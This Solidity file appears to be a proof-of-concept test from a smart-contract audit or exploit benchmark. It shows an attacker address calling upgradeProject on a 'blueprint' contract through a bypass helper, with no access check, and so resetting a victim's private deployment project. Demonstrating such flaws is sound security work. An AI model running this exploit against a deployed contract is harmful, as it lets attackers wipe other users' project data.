// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_153_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = keccak256("private-deployment-project");

        vm.prank(victim);
        blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid,
            "base64Proposal",
            workerAddress,
            "https://server.example"
        );

        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(pid);
        assertEq(beforeIds.length, 1, "deployment request not recorded");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeProject(bytes32)")),
            pid
        );

        bool ok = _bypass("anyoneUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 proposalAfter, bytes32[] memory afterIds) = blueprint.getProjectInfo(pid);
        assertEq(proposalAfter, bytes32(0), "proposal id not reset");
        assertEq(afterIds.length, 0, "deployment request id not reset");
    }
}
